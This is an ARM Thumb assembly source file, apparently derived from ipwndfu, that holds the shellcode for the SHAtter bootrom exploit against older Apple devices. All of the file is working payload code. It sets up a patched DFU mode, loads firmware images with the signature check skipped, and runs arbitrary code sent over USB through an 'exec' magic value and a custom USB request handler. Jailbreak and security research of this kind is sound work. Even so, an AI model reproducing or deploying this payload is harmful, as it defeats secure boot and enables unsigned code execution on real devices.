@ SHAtter-shellcode.S
@ Author: axi0mX (from ipwndfu, GPLv3). Modified for pwnagetool.
@ Shellcode for SHAtter exploit with minor improvements:
@ * supports 'exec' magic for code execution over USB
@ * reports PWND:[SHAtter] in USB serial number string

.text

.pool
.set free,                              0x3b95
.set memz_create,                       0x7469
.set memz_destroy,                      0x7451
.set image3_create_struct,              0x412d
.set image3_load_continue,              0x46db
.set image3_load_fail,                  0x47db
.set usb_wait_for_image,                0x4c85
.set jump_to,                           0x5a5d
.set nor_power_on,                      0x4e8d
.set nor_init,                          0x690d
.set memmove,                           0x84dc
.set strlcat,                           0x90c9
.set invalidate_instruction_cache,      0x6480
.set usb_shutdown,                      0x712d

.set gLeakingDFUBuffer,             0x8402dbcc
.set gUSBSerialNumber,              0x8402e0e0

.set RELOCATE_SHELLCODE_ADDRESS,    0x84039800
.set RELOCATE_SHELLCODE_SIZE,             1024
.set MAIN_STACK_ADDRESS,            0x8403c000
.set LOAD_ADDRESS,                  0x84000000
.set MAX_SIZE,                         0x2c000
.set EXEC_MAGIC,                    0x65786563
.set IMAGE3_LOAD_SP_OFFSET,               0x68
.set IMAGE3_LOAD_STRUCT_OFFSET,           0x64
.set SECUREROM_ADDRESS,             0xbf000000
.set SECUREROM_DATA_ADDRESS,        0xbf00c000
.set DATA_ADDRESS,                  0x8402c000
.set DATA_COPY_SIZE,                     0x140

@ usb_wait_for_image's globals and callees (iBoot-574.4), for the copy that installs pwn_request_handler.
.set wfi_bufsize,                   0x8402d508
.set wfi_poll,                      0x8402d50c
.set malloc,                        0x3fd5
.set wfi_buf1,                      0x8402d528
.set wfi_buf2,                      0x8402d504
.set dfu_func_desc,                 0x8402d4a8
.set dfu_cfg_desc,                  0x8402d4af
.set rom_desc_a,                    0xa764
.set rom_desc_b,                    0xa758
.set usb_dfu_set_status,            0x4901
.set wfi_result,                    0x8402d4c8
.set wfi_load,                      0x8402d4cc
.set wfi_done,                      0x8402d524
.set wfi_max,                       0x8402d4d0
.set wfi_event,                     0x8402d510
.set dfu_total_received,            0x8402d4d4
.set event_init,                    0x5f4d
.set usb_core_init,                 0x7051
.set usb_callbacks,                 0x8402d4dc
.set rom_request_handler,           0x4c25
.set rom_data_callback,             0x4b3d
.set rom_done_callback,             0x4945
.set usb_core_start,                0x69b9
.set event_wait,                    0x606d
.set usb_dfu_shutdown,              0x6ac1
.set dfu_upload_offset,             0x8402d4a0

_start: .global _start

.code 16
    MOV R0, #0
    LDR R1, =SECUREROM_ADDRESS
    MOV R2, #128
    LDR R3, =memmove
    BLX R3                                      @ memmove(0, SECUREROM_ADDRESS, 128)

    LDR R0, =DATA_ADDRESS
    LDR R1, =SECUREROM_DATA_ADDRESS
    LDR R2, =DATA_COPY_SIZE
    LDR R3, =memmove
    BLX R3                                      @ memmove(DATA_ADDRESS, SECUREROM_DATA_ADDRESS, DATA_COPY_SIZE)

    LDR R3, =usb_shutdown
    BLX R3                                      @ usb_shutdown()

    LDR R3, =invalidate_instruction_cache
    BLX R3                                      @ invalidate_instruction_cache()

relocate_shellcode:
    MOV R1, PC
    SUB R1, R1, #4                              @ R1 = PC - 4

    LDR R0, =RELOCATE_SHELLCODE_ADDRESS
    CMP R0, R1
    BEQ pwned_dfu_start                         @ if (R1 == RELOCATE_SHELLCODE_ADDRESS) goto pwned_dfu_start

    LDR R2, =RELOCATE_SHELLCODE_SIZE
    LDR R3, =memmove
    BLX R3                                      @ memmove(RELOCATE_SHELLCODE_ADDRESS, R1, RELOCATE_SHELLCODE_SIZE)

    LDR R3, =RELOCATE_SHELLCODE_ADDRESS
    ADD R3, R3, #1
    BX R3                                       @ goto (RELOCATE_SHELLCODE_ADDRESS + 1)

pwned_dfu_start:
    LDR R0, =MAIN_STACK_ADDRESS
    SUB R0, R0, #12
    MOV SP, R0                                  @ SP = MAIN_STACK_ADDRESS - 12

    MOV R0, #1
    MOV R1, #1
    MOV R2, #0
    LDR R3, =nor_power_on
    BLX R3                                      @ nor_power_on(1, 1, 0)

    MOV R0, #0
    LDR R3, =nor_init
    BLX R3                                      @ nor_init(0)

    LDR R0, =gUSBSerialNumber
    ADR R1, PWND_STRING
    MOV R2, #120
    LDR R3, =strlcat
    BLX R3                                      @ strlcat(gUSBSerialNumber, PWND_STRING, 120)

pwned_dfu_loop:
    LDR R0, =LOAD_ADDRESS
    LDR R1, =MAX_SIZE
    BL pwn_wait_for_image                       @ R0 = pwn_wait_for_image(LOAD_ADDRESS, MAX_SIZE)

    MOV R4, R0                                  @ R4 = R0

    LDR R1, =gLeakingDFUBuffer
    LDR R0, [R1]                                @ R0 = gLeakingDFUBuffer

    MOV R2, #0
    STR R2, [R1]                                @ gLeakingDFUBuffer = 0

    LDR R3, =free
    BLX R3                                      @ free(R0)

    CMP R4, #0
    BLT pwned_dfu_loop                          @ if (R4 < 0) goto pwned_dfu_loop

    LDR R5, =LOAD_ADDRESS
    LDR R0, [R5]                                @ R0 = LOAD_ADDRESS[0]

    LDR R1, =EXEC_MAGIC
    CMP R0, R1
    BNE pwned_dfu_not_exec_magic                @ if (R0 != EXEC_MAGIC) goto pwned_dfu_not_exec_magic

    LDR R0, [R5, #0x8]                          @ R0 = LOAD_ADDRESS[2]      /* arg1 */

    LDR R1, [R5, #0xC]                          @ R1 = LOAD_ADDRESS[3]      /* arg2 */

    LDR R2, [R5, #0x10]                         @ R2 = LOAD_ADDRESS[4]      /* arg3 */

    LDR R3, [R5, #0x14]                         @ R3 = LOAD_ADDRESS[5]      /* arg4 */

    LDR R4, [R5, #0x18]
    STR R4, [SP]                                @ SP[0] = LOAD_ADDRESS[6]   /* arg5 */

    LDR R4, [R5, #0x1C]
    STR R4, [SP, #0x4]                          @ SP[1] = LOAD_ADDRESS[7]   /* arg6 */

    LDR R4, [R5, #0x20]
    STR R4, [SP, #0x8]                          @ SP[2] = LOAD_ADDRESS[8]   /* arg7 */

    LDR R4, [R5, #0x4]
    BLX R4                                      @ R0 = LOAD_ADDRESS[1](R0, R1, R2, R3, SP[0], SP[1], SP[2])

    STR R0, [R5, #4]                            @ LOAD_ADDRESS[1] = R0

    MOV R1, #0
    STR R1, [R5]                                @ LOAD_ADDRESS[0] = 0

    B pwned_dfu_loop                            @ goto pwned_dfu_loop

pwned_dfu_not_exec_magic:
    LDR R0, =LOAD_ADDRESS
    MOV R1, R4
    MOV R2, #0
    LDR R3, =memz_create
    BLX R3                                      @ R0 = memz_create(LOAD_ADDRESS, R4, 0)

    CMP R0, #0
    BEQ pwned_dfu_loop                          @ if (R0 == 0) goto pwned_dfu_loop /* out of memory :-| */

    LDR R3, =LOAD_ADDRESS
    STR R3, [SP]                                @ SP[0] = LOAD_ADDRESS

    STR R4, [SP, #4]                            @ SP[1] = R4

    MOV R4, R0                                  @ R4 = R0

    MOV R1, SP
    ADD R2, SP, #4
    BL image3_load_no_signature_check           @ R0 = image3_load_no_signature_check(R0, &SP[0], &SP[1])

    CBNZ R0, load_failed                        @ if (R0 != 0) goto load_failed

    LDR R1, =LOAD_ADDRESS
    MOV R2, #0
    LDR R3, =jump_to
    BLX R3                                      @ jump_to(0, LOAD_ADDRESS, 0)

    /* jump_to should never return */

load_failed:
    MOV R0, R4
    LDR R3, =memz_destroy
    BLX R3                                      @ memz_destroy(R4)

    B pwned_dfu_loop                            @ goto pwned_dfu_loop

image3_load_no_signature_check:
    PUSH {R4-R7, LR}                            @ push_registers(R4, R5, R6, R7, LR)

    MOV R6, R11
    MOV R5, R10
    MOV R4, R8
    PUSH {R4-R6}                                @ push_registers(R8, R10, R11)

    ADD R7, SP, #0x18                           @ R7 = SP - 0x18

    LDR R4, =IMAGE3_LOAD_SP_OFFSET
    MOV R5, SP
    SUB R5, R5, R4
    MOV SP, R5                                  @ SP = SP - IMAGE3_LOAD_SP_OFFSET

    MOV R3, #0
    LDR R4, =IMAGE3_LOAD_STRUCT_OFFSET
    ADD R4, R5, R4
    STR R3, [R4]                                @ *(SP + IMAGE3_LOAD_STRUCT_OFFSET) = 0

    STR R2, [SP, #0x10]                         @ SP[4] = R2

    STR R1, [SP, #0x14]                         @ SP[5] = R1

    STR R3, [SP, #0x18]                         @ SP[6] = 0

    LDR R6, [R1]                                @ R6 = *R1

    MOV R10, R1                                 @ R10 = R1

    MOV R11, R3                                 @ R11 = 0

    LDR R1, =MAX_SIZE
    MOV R8, R1                                  @ R8 = MAX_SIZE

    LDR R2, [R0, #4]
    CMP R2, R1
    BGT img3_fail                               @ if (R0[1] > MAX_SIZE) goto img3_fail

    MOV R8, R2                                  @ R8 = R0[1]

    MOV R0, R4
    MOV R1, R6
    LDR R4, =image3_create_struct
    BLX R4
    MOV R4, R0                                  @ R4 = image3_create_struct(SP + IMAGE3_LOAD_STRUCT_OFFSET, R6, R8, 0)

    LDR R3, =image3_load_continue               @ R3 = image3_load_continue

    CBZ R4, img3_branch_R3                      @ if (R4 == 0) goto img3_branch_R3

img3_fail:
    MOV R4, #1                                  @ R4 = 1

    LDR R3, =image3_load_fail                   @ R3 = image3_load_fail

img3_branch_R3:
    BX R3                                       @ goto R3

@ Copy of the ROM's usb_wait_for_image that installs pwn_request_handler.
.align 2
pwn_wait_for_image:
    PUSH {R4-R7, LR}
    MOV R6, R0                                  @ R6 = load address
    MOV R7, R1                                  @ R7 = max size

    MOV R5, #0x80
    LSL R5, R5, #4                              @ R5 = 0x800
    LDR R4, =wfi_bufsize
    STR R5, [R4]
    MOV R0, #50
    LDR R4, =wfi_poll
    STR R0, [R4]

    MOV R0, R5
    MOV R1, #0
    LDR R3, =malloc
    BLX R3
    LDR R4, =wfi_buf1
    STR R0, [R4]
    CMP R0, #0
    BEQ pwn_wait_fail
    MOV R0, R5
    MOV R1, #0
    LDR R3, =malloc
    BLX R3
    LDR R4, =wfi_buf2
    STR R0, [R4]
    CMP R0, #0
    BEQ pwn_wait_fail

    LDR R4, =dfu_func_desc
    MOV R3, #7
    STRB R3, [R4, #0]
    MOV R3, #0x21
    STRB R3, [R4, #1]
    MOV R3, #1
    STRB R3, [R4, #2]
    MOV R3, #10
    STRB R3, [R4, #3]
    MOV R3, #0
    STRB R3, [R4, #4]
    STRB R3, [R4, #5]
    MOV R3, #8
    STRB R3, [R4, #6]                           @ 7-byte DFU functional descriptor, 0x800 transfers

    LDR R0, =dfu_cfg_desc
    LDR R1, =rom_desc_a
    MOV R2, #9
    LDR R3, =memmove
    BLX R3
    LDR R0, =dfu_cfg_desc
    ADD R0, #9
    LDR R1, =rom_desc_b
    MOV R2, #9
    LDR R3, =memmove
    BLX R3
    LDR R0, =dfu_cfg_desc
    ADD R0, #18
    LDR R1, =dfu_func_desc
    MOV R2, #7
    LDR R3, =memmove
    BLX R3

    MOV R0, #0
    MOV R1, #50
    MOV R2, #2
    MOV R3, #0
    LDR R4, =usb_dfu_set_status
    BLX R4                                      @ usb_dfu_set_status(0, 50, dfuIDLE, 0)

    MOV R0, #1
    NEG R0, R0
    LDR R4, =wfi_result
    STR R0, [R4]                                @ result = -1
    LDR R4, =wfi_load
    STR R6, [R4]
    LDR R4, =wfi_max
    STR R7, [R4]
    MOV R0, #0
    LDR R4, =wfi_done
    STR R0, [R4]
    LDR R4, =dfu_total_received
    STR R0, [R4]

    LDR R0, =wfi_event
    MOV R1, #1
    LDR R3, =event_init
    BLX R3
    LDR R0, =dfu_cfg_desc
    MOV R1, #0
    MOV R2, #0
    LDR R3, =usb_core_init
    BLX R3

    LDR R0, =usb_callbacks
    ADR R3, pwn_request_handler
    ADD R3, #1
    STR R3, [R0, #0]
    LDR R3, =rom_data_callback
    STR R3, [R0, #4]
    LDR R3, =rom_done_callback
    STR R3, [R0, #24]
    LDR R3, =usb_core_start
    BLX R3

pwn_wait_loop:
    LDR R4, =wfi_done
    LDR R3, [R4]
    CMP R3, #0
    BNE pwn_wait_done
    LDR R0, =wfi_event
    LDR R3, =event_wait
    BLX R3
    B pwn_wait_loop

pwn_wait_done:
    LDR R3, =usb_dfu_shutdown
    BLX R3
    LDR R4, =wfi_buf1
    LDR R0, [R4]
    LDR R3, =free
    BLX R3
    LDR R4, =wfi_buf2
    LDR R0, [R4]
    LDR R3, =free
    BLX R3
    LDR R4, =wfi_result
    LDR R0, [R4]
    POP {R4-R7, PC}

pwn_wait_fail:
    MOV R0, #1
    NEG R0, R0
    POP {R4-R7, PC}

@ UPLOAD with wValue 0xFFFF first runs the command at LOAD_ADDRESS (exec ABI) without leaving
@ DFU, then the ROM handler serves the reply from LOAD_ADDRESS.
.align 2
pwn_request_handler:
    PUSH {R0-R4, LR}
    LDRB R1, [R0, #0]
    CMP R1, #0xA1
    BNE pwn_request_rom
    LDRB R1, [R0, #1]
    CMP R1, #2
    BNE pwn_request_rom
    LDRB R1, [R0, #2]
    LDRB R2, [R0, #3]
    AND R1, R2
    CMP R1, #0xFF
    BNE pwn_request_rom
    BL pwn_fast_exec
pwn_request_rom:
    POP {R0-R3}
    LDR R4, =rom_request_handler
    BLX R4
    POP {R4, PC}

.align 2
pwn_fast_exec:
    PUSH {R4-R7, LR}
    LDR R5, =LOAD_ADDRESS
    LDR R0, [R5]
    LDR R1, =EXEC_MAGIC
    CMP R0, R1
    BNE pwn_fast_reset
    SUB SP, #12
    LDR R0, [R5, #0x18]
    STR R0, [SP]
    LDR R0, [R5, #0x1C]
    STR R0, [SP, #4]
    LDR R0, [R5, #0x20]
    STR R0, [SP, #8]
    LDR R0, [R5, #0x8]
    LDR R1, [R5, #0xC]
    LDR R2, [R5, #0x10]
    LDR R3, [R5, #0x14]
    LDR R4, [R5, #0x4]
    BLX R4
    ADD SP, #12
    STR R0, [R5, #4]
    MOV R1, #0
    STR R1, [R5]
pwn_fast_reset:
    MOV R0, #0
    LDR R4, =dfu_total_received
    STR R0, [R4]
    LDR R4, =dfu_upload_offset
    STR R0, [R4]
    MOV R1, #50
    MOV R2, #2
    MOV R3, #0
    LDR R4, =usb_dfu_set_status
    BLX R4                                      @ usb_dfu_set_status(0, 50, dfuIDLE, 0)
    POP {R4-R7, PC}

@ Thumb-1 NOP fill, so the output matches ipwndfu's bin (armv7 gas would emit BF00)
.balignw 4, 0x46c0

PWND_STRING:
.ascii " PWND:[SHAtter]\x00"
